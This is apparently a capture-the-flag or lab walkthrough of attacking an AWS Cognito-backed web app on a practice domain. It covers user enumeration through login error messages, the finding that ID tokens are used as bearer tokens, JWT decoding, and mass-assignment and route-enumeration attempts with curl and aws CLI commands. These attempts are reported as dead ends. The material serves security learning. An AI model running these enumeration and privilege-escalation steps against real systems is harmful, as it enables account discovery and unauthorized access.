1. **Mapped the app in the browser**.
   Before touching Cognito APIs directly, load the app in the browser and make sure the dev tools is open and check first on Elements Tab and inspect the `<body>` to see if theres any inline `<script>` tag which for this case it was all client-side logic the Cognito config, auth calls etc was inline inside a single `<script>`

2. **Found a real username**. The site's `footer` section disclosed a real account `email:cory@hacksmarter.hsm`
3. **Confirmed the account exists via the login form error behavior**.
   > Random or invalid emails - showing `user does not exist`
   > `cory@hacksmarter.hsm` with a wrong password - `Incorrect password`

This confirmed a valid, existing target account without yet giving a usable password.

4. **Extracted Cognito configuration and API endpoint from the inline script**

```bash
const COGNITO_CONFIG = { userPoolId: 'us-east-1_xxxxxxxxx', clientId: 'xxxxxxxxxxxxxxxxxxxxxxxxxx' };
const API_URL = 'https://xxxxxxxxxx.execute-api.us-east-1.amazonaws.com';

```

5. Another finding in `<script>` is they are using the ID token as a bearer token

```js
localStorage.setItem('id_token', data.tokens.id_token);
...
headers: { 'Authorization': `Bearer ${token}` }  // token = id_token, not access_token
```

> This is a serious issue since the ID token is meant to tell the client who the user is and its not supposed to be the authorization credential for API calls (thats what the access token is for).

> The backends that use the ID token for authorization are almost alwyas doing one of these 2 sloppy things:

- Decoding the JWT payload directly and trusting whatever claims are in it incluidng custom attributes to make an authorization decision
- Not distinguishing `token_use: "id"` vs `token_use: "access"` at all when validating. Anyways onto to the next step

6. **Once you have Pool ID + CLient ID enumerate directly**
   You can't always tell from the frontend JS what ExplicitAuthFlows are enabled server-side.Test directly

```bash
   aws cognito-idp initiate-auth \
   --client-id <CLIENT_ID> \
   --auth-flow USER_PASSWORD_AUTH \
   --auth-parameters USERNAME=nonexistent@hacksmarter.hsm,PASSWORD=wrongpass \
   --region <REGION>

   # output
   aws: [ERROR]: An error occurred (UserNotFoundException) when calling the InitiateAuth operation: User does not exist.
```

```bash
   aws cognito-idp initiate-auth \
   --client-id <CLIENT_ID> \
   --auth-flow USER_PASSWORD_AUTH \
   --auth-parameters USERNAME=cory@hacksmarter.hsm,PASSWORD=wrongpass \
   --region <REGION>

   # output
   aws: [ERROR]: An error occurred (NotAuthorizedException) when calling the InitiateAuth operation: Incorrect username or password.

```

> The error type tells you a lot as you can see above I tried with real user and non existent user.

- `NotAuthorizedException` - flow is enabled, credentials just wrong and says `user does not exist`
- `UserNotFoundException` - this is user-enumeration oracle if it appears inconsistently between known-bad and real usernames.

6. **Observed the auth flow**

> /register and /login calls the custom Lambda backend not Cognito directly from the browser

```bash
# registering new user
curl -s -X POST https://xxxx.execute-api.us-east-1.amazonaws.com/register -H 'Content-Type: application/json' \
  -d '{"email":"carol@hacksmarter.hsm","password":"TempPass1235"}'

# output
{"message":"Registration Successful."}

# loggin in with new user credentials
curl -s -X POST https://xxxx.execute-api.us-east-1.amazonaws.com/login -H 'Content-Type: application/json'   -d '{"email":"carol@hacksmarter.hsm","password":"TempPass1235"}' | jq

# output
{
  "message": "Login Successful",
  "tokens": {
    "id_token": "<id-token>",
    "access_token": "<access-token>" }
}

# Decoding the ID token payload
echo '<id_token>' | cut -d. -f2 | base64 -d 2>/dev/null | jq

# output
{
  "sub": "xxxx",
  "amr": [
    "pwd"
  ],
  "iss": "https://cognito-idp.us-east-1.amazonaws.com/us-east-1_xxxx",
  "cognito:username": "xxxx",
  "origin_jti": "xxx",
  "aud": xxx",
  "acr": "urn:cognito:loa:1",
  "event_id": "xxx",
  "token_use": "id",
  "auth_time": 1796367291,
  "exp": 1796370891,
  "iat": 1796367291,
  "jti": "xxx",
  "email": "carol@hacksmarter.hsm"
}

```

> The backend returns Cognito's id_token and access_token; the frontend stores and sends the id_token as the bearer token for /profile and /update-profile
> /profile returns an app-level role field example "role":"user" a database attribture not JWT claim

7. **Registered a test account and no verification gate blocking login**

8. **Dead ends ruled out**: Didnt work out for this project

> Mass assignment on /register and /update-profile with extra fields like role, custom:role, isAdmin, cognito:groups had no effect on the token or stored profile

```bash
curl -s -X POST $API_URL/register -H 'Content-Type: application/json' \
-d '{"email":"attacker2@test.com","password":"TempPass123!","custom:role":"admin"}'
```

```bash
curl -s -X POST $API_URL/register -H 'Content-Type: application/json' \
-d '{"email":"attacker3@test.com","password":"TempPass123!","role":"admin","isAdmin":true}'
```

> /update-profile turned out to be a non-functional mock always returns success, never persists

```bash
curl -s -X POST $API_URL/update-profile -H "Content-Type: application/json" -H "Authorization: Bearer <id_token>" \
-d '{"name":"test","custom:role":"admin"}'
```

> /update-profile turned out to be a non-functional mock — always returns success, never persists.

```bash
curl -s -X POST $API_URL/update-profile -H "Content-Type: application/json" -H "Authorization: Bearer <id_token>" \
-d '{"name":"x","email":"<the admin email you found earlier>"}'
```

> Route enumeration (/admin, /users, /set-role) all returned 404,no hidden endpoints
